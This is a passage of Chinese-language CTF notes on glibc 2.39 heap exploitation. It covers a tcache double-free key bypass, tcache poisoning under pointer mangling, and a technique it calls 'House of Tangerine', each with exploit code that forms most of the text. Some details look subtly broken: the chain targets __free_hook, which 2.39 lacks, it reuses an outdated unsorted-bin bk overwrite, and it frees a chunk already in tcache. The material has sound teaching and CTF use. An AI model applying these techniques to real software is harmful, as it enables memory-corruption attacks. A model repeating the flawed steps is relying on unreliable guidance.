- **`calloc` 在 2.39 上绕过 tcache：** `__libc_calloc` 直接调用 `_int_malloc`（malloc.c:3754），从不走仅存在于 `__libc_malloc`（malloc.c:3304-3327）中的 tcache 快速路径。`calloc` 从 tcache 取块是 glibc 2.41 的变更：`tcache_try_malloc`（定义于 malloc.c:3349，在 malloc.c:3795 由 `__libc_calloc` 调用）。在 2.39 上，`calloc` 既不会弹出 tcache chunk，也不会执行 key 检查。

```python
# tcache 2.39: key at +0x08 (process-wide), counts uint16_t, entries at +0x80, count 7, calloc bypasses tcache

# Double-free detection (tcache_put):
#   e->key = tcache_key;
#   if (counts[bin] >= 7) goto fastbin;
#   if (e->key == tcache_key) abort("double free or corruption (out)");

# tcache_get (malloc):
#   e = entries[bin];
#   entries[bin] = REVEAL_PTR(e->next);
#   --counts[bin];

# Safe-linked next: next = PROTECT_PTR(chunk_addr, target)
#   PROTECT_PTR(pos, ptr) = ptr ^ (pos >> 12)
```

**Double-free key 检测绕过模式：**

```python
from pwn import *

# Scenario: UAF gives double-free on same chunk without intermediate malloc.
# On 2.39, second free aborts if e->key already == tcache_key.

# 1. Allocate and free once (key written, count=1)
p = malloc(0x40)
free(p)  # chunk->key = tcache_key

# 2. Reallocate (malloc pops from tcache, key field becomes user data)
q = malloc(0x40)  # same chunk, now allocated; key field is writable payload area
# Overwrite key field at +0x08 to break detection
payload = p64(0) + p64(0)  # +0x00 next, +0x08 key = 0 (not equal to tcache_key)
edit(q, payload)

# 3. Free again — now e->key != tcache_key, so second free succeeds (no abort)
free(q)  # bypassed!

# 4. calloc is tcache-neutral on 2.39, tcache-aware on 2.41+:
#    On 2.39 calloc never pops tcache, so it cannot clear a stale key and a
#    double-free still aborts on the key check — use calloc as grooming that
#    leaves counts[] and keys untouched:
free(p)  # after bypass, chunk is in tcache again with fresh key
r = calloc(1, 0x40)  # 2.39: fresh chunk via _int_malloc, tcache state unchanged
#    On 2.41+ calloc pops from tcache and zero-fills: if it reuses a chunk you
#    still hold a dangling pointer to, the in-memory key field is cleared to 0,
#    so a stale free passes the e->key != tcache_key fast check.

# 5. Classic tcache poisoning after bypass:
#    Free -> edit fd (mangled) -> malloc -> malloc returns target
free(p)
edit(p, p64((target ^ (p_addr >> 12))))  # mangle fd at +0x00
malloc(0x40)  # pop p
malloc(0x40)  # returns target → arbitrary write
```

**面向 CTF（2024+）的关键要点：**
- 构造伪造 tcache chunk 时始终考虑 `key at +0x08`——在第二次 free 前将其置零或设为非 key 值。
- Count 7：同大小 free 7 次后，第 8 次 free 会漏到 unsorted/fastbin——可用于强制走 largebin 路径（见 Largebin 攻击）。
- `calloc` 在 2.39（直至 2.40）上绕过 tcache：题目中经由 `calloc` 的分配从不触碰 tcache 状态，因此 calloc 非常适合在不扰动 counts/keys 的情况下做布局整理。从 2.41 开始，`calloc` 共享 tcache 路径（`tcache_try_malloc`），所以通过 `calloc` 也能进行 tcache 投毒——但你必须考虑隐式 `memset(0)` 会覆盖 next/key 字段。

---

## House of Tangerine — tcache Count + Unsorted Bin 变体

**适用场景：** glibc 2.39（Ubuntu 24.04），其中 tcache count 为 7 且 `calloc` 绕过 tcache（`__libc_calloc` 直接进入 `_int_malloc`）。House of Tangerine 在 tcache 与 unsorted bin 之间架桥，无需直接溢出进入 `fd` 即可获得任意写。

**漏洞要求：** 能够破坏 `counts[]` 字节或泄漏堆的 UAF 或单字节溢出，以及分配大 chunk 的能力。

**核心思路：**
1. 填满 `0x40` 大小的 tcache bin（count 7），使下一次 `free(0x40)` 进入 unsorted bin 而非 tcache。
2. 利用 UAF 将另一个大小（或同一大小）的 tcache count 字节破坏为 `0xff`，使额外的 `malloc` 令计数下溢，随后通过 tcache stash 实现越界写。
3. 释放一个落入 unsorted bin 的大 chunk（>0x400），然后分配以触发 largebin 排序，将 `main_arena` 写入某个 tcache `next` 指针。

**最小利用示例：**

```python
# 1. Fill tcache 0x40 count to 7
chunks = [malloc(0x40) for _ in range(8)]
for c in chunks[:7]:
    free(c)                      # tcache count = 7 (full)
free(chunks[7])                  # 8th free → unsorted bin (not tcache)
# chunks[7] now in unsorted with fd/bk = main_arena+...

# 2. Corrupt tcache count for 0x40 to 0xff via UAF on tcache_perthread_struct
#    tcache_perthread_struct is allocated at heap base via first malloc
#    Overflow from adjacent chunk into counts[bin_index] byte
edit(overflow_chunk, p16(0xffff))  # set count byte to large value

# 3. Drain tcache to trigger stashing unlink (see tcache Stashing Unlink Attack)
#    Now malloc from largebin will stash remaining chunks into tcache,
#    and corrupted count allows writing main_arena pointer to arbitrary target
for _ in range(7):
    malloc(0x40)

# 4. Corrupt unsorted chunk's bk to target-0x10
edit(unsorted_chunk, bk=target-0x10)
malloc(0x40)  # stashes bk → target gets linked into tcache → next malloc returns target
malloc(0x40)
pwn = malloc(0x40)  # == target → arbitrary write (e.g., __free_hook / _IO_list_all)
```

**为什么 2.39 很重要：** 在 2.39 上，`calloc` 绕过 tcache，因此 House of Tangerine 的 `count` 破坏可以用不影响 counts 的 `calloc` 分配来稳定。在 2.41+ 上，`calloc` 共享 tcache 路径并递减同一个 `counts[]` 条目，因此攻击者必须将其考虑在内，或利用 `count 7` 饱和来显式强制走 unsorted bin 路径。

**参考：** House of Tangerine — 2024 CTF，House of Muney / tcache stash 的 glibc 2.39 适配。

关于 CTF 特有的 UAF、tcache 与自定义分配器利用变体，请继续阅读 [heap-techniques-2.md](heap-techniques-2.md)。
